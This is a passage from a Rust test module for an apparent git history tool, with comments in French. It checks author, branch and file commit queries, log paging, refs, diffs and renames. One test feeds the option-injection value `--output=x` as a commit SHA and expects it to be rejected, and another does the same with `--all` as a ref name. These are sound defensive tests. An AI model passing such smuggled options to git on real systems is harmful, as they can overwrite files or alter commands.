        // `al@x.fr` ne prend pas les commits d'`alice@x.fr` (ni l'inverse) ; casse ignorée.
        let mut got = author_commits(p, &["ALICE@x.fr".into()]).unwrap();
        got.sort();
        let mut want = vec![a1, a2];
        want.sort();
        assert_eq!(got, want);
        assert_eq!(author_commits(p, &["al@x.fr".into()]).unwrap().len(), 1);
        assert!(author_commits(p, &[]).unwrap().is_empty());
        // Points et crochets pris tels quels, même si l'utilisateur préfère les expressions étendues.
        assert!(author_commits(p, &["alice@x?fr".into(), "al.ce@x.fr".into()]).unwrap().is_empty());
        run(Some(p), &["config", "grep.patternType", "extended"]).unwrap();
        commit("Plus", "a+b@x.fr", "5");
        assert_eq!(author_commits(p, &["a+b@x.fr".into()]).unwrap().len(), 1);
    }

    #[test]
    fn commits_of_a_branch() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        crate::git::tests::commit_file(p, "a.txt", "1");
        let base = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        run(Some(p), &["switch", "-q", "-c", "autre"]).unwrap();
        crate::git::tests::commit_file(p, "b.txt", "1");
        let mine = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        run(Some(p), &["switch", "-q", "-"]).unwrap();
        crate::git::tests::commit_file(p, "c.txt", "1");
        let got = ref_commits(p, "refs/heads/autre").unwrap();
        assert_eq!(got[0], mine);
        assert!(got.contains(&base));
        assert_eq!(got.len().to_string(), run(Some(p), &["rev-list", "--count", "autre"]).unwrap().trim());
        assert_eq!(ref_commits(p, "refs/heads/absente").unwrap_err(), "ref_not_found");
        assert_eq!(ref_commits(p, "--all").unwrap_err(), "ref_not_found");
    }

    #[test]
    fn authors_without_email_are_found_by_name() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        let commit = |name: &str, email: &str, file: &str| {
            std::fs::write(p.join(file), file).unwrap();
            run(Some(p), &["add", file]).unwrap();
            run(Some(p), &["-c", &format!("user.name={name}"), "-c", &format!("user.email={email}"), "commit", "-qm", file]).unwrap();
            run(Some(p), &["rev-parse", "HEAD"]).unwrap()
        };
        let z1 = commit("Zoé [dev]", "", "1");
        commit("Yann", "", "2");
        let z2 = commit("Zoé [dev]", "", "3");
        commit("Zoé [dev] bis", "", "4");
        let z3 = commit("zoé [DEV]", "", "5");
        let list = authors(p).unwrap();
        // Des auteurs distincts, pas un seul « sans e-mail » ; la casse du nom ne compte pas.
        assert_eq!(list.len(), 3);
        let zoe = list.iter().find(|a| a.name == "Zoé [dev]").unwrap();
        assert_eq!((zoe.count, zoe.id.as_str()), (3, "<>Zoé [dev]"));
        let mut got = author_commits(p, &[zoe.id.clone()]).unwrap();
        got.sort();
        let mut want = vec![z1, z2, z3];
        want.sort();
        assert_eq!(got, want);
        assert!(author_commits(p, &["<>".into()]).unwrap().is_empty());
    }

    #[test]
    fn commits_touching_a_file_on_every_branch() {
        let repo = crate::git::tests::temp_repo();
        let p = repo.path();
        std::fs::create_dir(p.join("d")).unwrap();
        crate::git::tests::commit_file(p, "d/a.txt", "1");
        let first = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        crate::git::tests::commit_file(p, "b.txt", "1");
        run(Some(p), &["switch", "-q", "-c", "autre"]).unwrap();
        crate::git::tests::commit_file(p, "d/a.txt", "2");
        let other = run(Some(p), &["rev-parse", "HEAD"]).unwrap();
        run(Some(p), &["switch", "-q", "main"]).unwrap();
        assert_eq!(file_commits(p, "d/a.txt").unwrap(), [other.clone(), first.clone()]);
        assert_eq!(file_commits(p, "d").unwrap(), [other, first]);
        assert!(file_commits(p, "absent.txt").unwrap().is_empty());
    }

    #[test]
    fn detects_binary_diff() {
        let d = parse_diff("diff --git a/i.png b/i.png\nindex 1..2\nBinary files a/i.png and b/i.png differ");
        assert!(d.binary);
        assert!(d.hunks.is_empty());
    }

    #[test]
    fn rejects_non_sha_arguments() {
        assert_eq!(check_sha("--output=x").unwrap_err(), "invalid_sha");
        assert_eq!(check_sha("abc").unwrap_err(), "invalid_sha");
        assert!(check_sha("a91f3c2").is_ok());
    }

    // --- Sur de vrais dépôts ---------------------------------------------

    #[test]
    fn log_of_empty_repo_is_empty() {
        let repo = temp_repo();
        assert!(log(repo.path(), 0, 100).unwrap().is_empty());
        let r = refs(repo.path()).unwrap();
        assert!(r.head.is_none() && r.refs.is_empty());
        assert_eq!(r.head_branch.as_deref(), Some("main"));
    }

    #[test]
    fn log_lists_all_branches_children_first_and_pages() {
        let repo = temp_repo();
        let p = repo.path();
        commit_file(p, "a.txt", "1");
        git(p, &["checkout", "-q", "-b", "feature"]);
        commit_file(p, "b.txt", "1");
        git(p, &["checkout", "-q", "main"]);
        commit_file(p, "c.txt", "1");
        git(p, &["merge", "-q", "--no-ff", "-m", "fusion", "feature"]);
        git(p, &["stash", "list"]); // pas de stash : rien ne doit casser

        let all = log(p, 0, 100).unwrap();
        assert_eq!(all.len(), 4);
        assert_eq!(all[0].subject, "fusion");
        assert_eq!(all[0].parents.len(), 2);
        // Chaque commit apparaît avant ses parents.
        for (i, c) in all.iter().enumerate() {
            for parent in &c.parents {
                let j = all.iter().position(|x| &x.sha == parent).unwrap();
                assert!(j > i);
            }
        }
        // Pagination.
        let page = log(p, 1, 2).unwrap();
        assert_eq!(page, all[1..3].to_vec());
    }

    #[test]
    fn log_excludes_stashes() {
        let repo = temp_repo();
        let p = repo.path();
        commit_file(p, "a.txt", "1");
        std::fs::write(p.join("a.txt"), "2").unwrap();
        git(p, &["stash", "-q"]);
        assert_eq!(log(p, 0, 100).unwrap().len(), 1);
        // Les notes non plus : leurs commits ne font pas partie de l'historique du code.
        git(p, &["notes", "add", "-m", "une note"]);
        assert_eq!(log(p, 0, 100).unwrap().len(), 1);
    }

    #[test]
    fn refs_reads_branches_tags_and_head() {
        let repo = temp_repo();
        let p = repo.path();
        commit_file(p, "a.txt", "1");
        git(p, &["tag", "-a", "v1", "-m", "version 1"]);
        git(p, &["branch", "autre"]);
        let head = git(p, &["rev-parse", "HEAD"]);

        let r = refs(p).unwrap();
        assert_eq!(r.head.as_deref(), Some(head.as_str()));
        assert_eq!(r.head_branch.as_deref(), Some("main"));
        let tag = r.refs.iter().find(|x| x.kind == "tag").unwrap();
        assert_eq!(tag.target, head, "le tag annoté est déréférencé vers son commit");
        assert_eq!(r.refs.iter().filter(|x| x.kind == "local").count(), 2);

        git(p, &["checkout", "-q", "--detach"]);
        assert!(refs(p).unwrap().head_branch.is_none());
    }

    #[test]
    fn full_file_diff_keeps_every_line_in_one_hunk() {
        let repo = temp_repo();
        let p = repo.path();
        let lines: Vec<String> = (1..=30).map(|i| format!("ligne {i}")).collect();
        commit_file(p, "a.txt", &(lines.join("
") + "
"));
        let mut changed = lines.clone();
        changed[0] = "première".into();
        changed[29] = "dernière".into();
        commit_file(p, "a.txt", &(changed.join("
") + "
"));
        let sha = git(p, &["rev-parse", "HEAD"]);

        // Contexte de 3 lignes : deux blocs ; fichier entier : un seul, avec toutes les lignes.
        assert_eq!(diff(p, &sha, "a.txt", None, false, false).unwrap().hunks.len(), 2);
        let full = diff(p, &sha, "a.txt", None, false, true).unwrap();
        assert_eq!(full.hunks.len(), 1);
        assert_eq!(full.hunks[0].lines.iter().filter(|l| l.kind != "-").count(), 30);
    }

    #[test]
    fn details_and_diff_of_a_commit() {
        let repo = temp_repo();
        let p = repo.path();
        commit_file(p, "a.txt", "un\ndeux\ntrois\n");
        let root = git(p, &["rev-parse", "HEAD"]);
        std::fs::write(p.join("a.txt"), "un\nDEUX\ntrois\n").unwrap();
        std::fs::write(p.join("b.txt"), "nouveau\n").unwrap();
        git(p, &["add", "."]);
        git(p, &["commit", "-q", "-m", "Titre", "-m", "Corps du message\nsur deux lignes"]);
        let sha = git(p, &["rev-parse", "HEAD"]);

        let d = details(p, &sha).unwrap();
        assert_eq!(d.subject, "Titre");
        assert_eq!(d.body, "Corps du message\nsur deux lignes");
        assert_eq!(d.parents, vec![root.clone()]);
        assert_eq!(d.author, "Test");
        let st: Vec<_> = d.files.iter().map(|f| (f.status.as_str(), f.path.as_str())).collect();
        assert_eq!(st, vec![("M", "a.txt"), ("A", "b.txt")]);

        let fd = diff(p, &sha, "a.txt", None, false, false).unwrap();
        let changed: Vec<_> = fd.hunks[0]
            .lines
            .iter()
            .filter(|l| l.kind != " ")
            .map(|l| (l.kind.as_str(), l.text.as_str()))
            .collect();
        assert_eq!(changed, vec![("-", "deux"), ("+", "DEUX")]);

        // Commit racine : tout est ajouté, comparé à l'arbre vide.
        let r = details(p, &root).unwrap();
        assert_eq!(r.files[0].status, "A");
        let rd = diff(p, &root, "a.txt", None, false, false).unwrap();
        assert_eq!(rd.hunks[0].lines.len(), 3);
        assert!(rd.hunks[0].lines.iter().all(|l| l.kind == "+"));
    }

    #[test]
    fn details_detects_renames_and_diffs_them() {
        let repo = temp_repo();
        let p = repo.path();
        commit_file(p, "ancien.txt", "a\nb\nc\nd\ne\n");
        git(p, &["mv", "ancien.txt", "nouveau.txt"]);
        std::fs::write(p.join("nouveau.txt"), "a\nb\nc\nd\nE\n").unwrap();
        git(p, &["add", "."]);
        git(p, &["commit", "-q", "-m", "renommage"]);
        let sha = git(p, &["rev-parse", "HEAD"]);

        let d = details(p, &sha).unwrap();
        assert_eq!(d.files.len(), 1);
        assert_eq!(d.files[0].status, "R");
        assert_eq!(d.files[0].old_path.as_deref(), Some("ancien.txt"));

        let fd = diff(p, &sha, "nouveau.txt", Some("ancien.txt"), false, false).unwrap();
        let changed: Vec<_> = fd.hunks[0].lines.iter().filter(|l| l.kind != " ").collect();
        assert_eq!(changed.len(), 2, "seule la ligne modifiée apparaît, pas tout le fichier");
    }

    #[test]
    fn diff_treats_file_names_literally() {
        let repo = temp_repo();
        let p = repo.path();
        // `[ab].txt` est un nom valide sous Windows ; comme motif, il désignerait `a.txt`.
        commit_file(p, "[ab].txt", "1\n");
        commit_file(p, "a.txt", "1\n");
        std::fs::write(p.join("[ab].txt"), "2\n").unwrap();
        std::fs::write(p.join("a.txt"), "2\n").unwrap();
        git(p, &["add", "."]);
        git(p, &["commit", "-q", "-m", "deux fichiers"]);
        let sha = git(p, &["rev-parse", "HEAD"]);
        let fd = diff(p, &sha, "[ab].txt", None, false, false).unwrap();
        assert_eq!(fd.hunks.len(), 1, "seul [ab].txt, pas a.txt (que le motif [ab] désignerait)");
    }

    #[test]
    fn details_of_unknown_commit_fails() {
        let repo = temp_repo();
        commit_file(repo.path(), "a.txt", "1");
        assert!(details(repo.path(), "deadbeefdeadbeef").is_err());
    }
}
